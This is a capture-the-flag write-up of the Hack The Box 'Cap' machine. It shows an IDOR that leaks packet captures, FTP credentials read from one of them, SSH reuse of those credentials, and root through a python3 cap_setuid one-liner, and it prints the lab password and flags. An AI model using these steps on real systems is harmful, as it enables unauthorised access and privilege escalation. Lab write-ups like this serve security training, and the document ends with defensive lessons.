# HTB — Cap (Easy/Linux)

![HTB](https://img.shields.io/badge/HackTheBox-Cap-9FEF00?style=flat&logo=hackthebox&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Status](https://img.shields.io/badge/Status-Pwned-red)
![Techniques](https://img.shields.io/badge/IDOR-Web-orange)
![PrivEsc](https://img.shields.io/badge/Linux_Capabilities-PrivEsc-purple)

## Summary

Cap is a Linux machine running a web-based network 
monitoring dashboard. The application is vulnerable to 
IDOR (Insecure Direct Object Reference), allowing access 
to packet capture files belonging to other users. One of 
these files contains FTP credentials transmitted in 
cleartext. These credentials are reused for SSH access, 
granting an initial foothold. Privilege escalation is 
achieved by abusing a misconfigured Linux capability 
assigned to Python3 (`cap_setuid`), allowing full root 
access.

**Attack Chain:** IDOR → PCAP Analysis → Credential Reuse → 
Linux Capabilities Exploitation

---

## Reconnaissance

### Port Scan

```bash
nmap -sV -sC -oN nmap_cap.txt 10.129.29.180
```

**Results:**

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Gunicorn — Security Dashboard

![Nmap Scan](screenshot/01-nmap-scan.png)

Three ports open. Port 80 exposes a web application 
titled "Security Dashboard" running on Gunicorn, 
a Python WSGI server. This is the primary attack surface.

---

## Enumeration

### Web Application — Port 80

Navigating to `http://10.129.29.180` reveals a network 
monitoring dashboard. The application offers three 
functionalities accessible via the navigation menu:

- `/ip` — displays the server's network interface 
  configuration (ifconfig output)
- `/netstat` — displays active network connections
- `/capture` — triggers a new network capture and 
  redirects to `/data/[id]`

After triggering a capture, the browser redirects to 
`/data/2`, displaying packet statistics and a Download 
button for the `.pcap` file.

![Web Dashboard](screenshot/02-web-dashboard.png)

---

## Vulnerability Analysis — IDOR

The endpoint `/data/[id]` uses a sequential integer as 
identifier with no authorization check. The application 
does not verify whether the requested capture belongs 
to the authenticated user.

**Test:**

/data/2  → 0 packets (current user session)
/data/1  → 0 packets
/data/0  → 72 packets ← data from another user

Navigating to `/data/0` reveals a capture with 72 
packets belonging to a different user session. The 
Download button retrieves the file `0.pcap`.

![IDOR Exploit](screenshot/03-idor-data0.png)

**CVE Reference:** CWE-639 — Authorization Bypass Through 
User-Controlled Key

---

## Credential Extraction — PCAP Analysis

Opening `0.pcap` in Wireshark and applying the filter:
ftp

The FTP session is visible in plaintext, revealing 
authentication credentials:

USER nathan
PASS Buck3tH4TF0RM3!

![Wireshark FTP Credentials](screenshot/04-wireshark-ftp-filter.png)

FTP transmits credentials in cleartext with no 
encryption. Any network capture between client and 
server exposes authentication data directly.

---

## Exploitation — Initial Access

Credentials obtained from the PCAP are reused for SSH 
access (credential reuse is a common misconfiguration 
in real environments):

```bash
ssh nathan@10.129.29.180
# Password: Buck3tH4TF0RM3!
```

```bash
whoami
# nathan

cat ~/user.txt
# b851214819e12d750b97790f62a8a29e
```

![User Flag](screenshot/05-ssh-user-flag.png)

---

## Privilege Escalation — Linux Capabilities

### Enumeration

```bash
getcap -r / 2>/dev/null
```

**Output:**

/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep

`/usr/bin/python3.8` has `cap_setuid` assigned. This 
capability allows a process to change its UID arbitrarily, 
including to UID 0 (root), without requiring the SUID bit 
or sudo privileges.

### Exploitation

```bash
python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
```

```bash
whoami
# root

cat /root/root.txt
# fa44f00cfe90574ba09f2cc6e2bebb2a
```

![Root Flag](screenshot/06-root-flag.png)

---

## Lessons Learned

### Offensive Perspective
- IDOR vulnerabilities require only parameter manipulation 
  — no authentication bypass needed
- Legacy protocols like FTP expose credentials to any 
  passive network observer
- Linux capabilities are a frequently overlooked 
  privilege escalation vector, especially on developer 
  or monitoring machines

### Defensive Perspective
- Implement server-side authorization checks on all 
  object references — never trust client-supplied IDs
- Replace FTP with SFTP or SCP for all file transfers
- Audit Linux capabilities regularly: 
  `getcap -r / 2>/dev/null`
- Apply principle of least privilege — Python should 
  never require `cap_setuid` in production
- Monitor for `os.setuid()` calls in process logs

---

## Attack Chain Summary

NMAP — 3 ports discovered (21, 22, 80)
↓
Web Enumeration — /data/[id] endpoint identified
↓
IDOR — /data/0 accessed without authorization
↓
PCAP Download — 0.pcap retrieved
↓
Wireshark Analysis — FTP credentials in cleartext
↓
SSH Login — nathan:Buck3tH4TF0RM3!
↓
getcap — python3 cap_setuid identified
↓
Capabilities Exploit — os.setuid(0)
↓
ROOT ✅

---

## References

- [CWE-639: Authorization Bypass Through 
  User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html)
- [Linux Capabilities Man Page](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [vsftpd Documentation](https://security.appspot.com/vsftpd.html)
- [HackTheBox — Cap](https://app.hackthebox.com/machines/Cap)
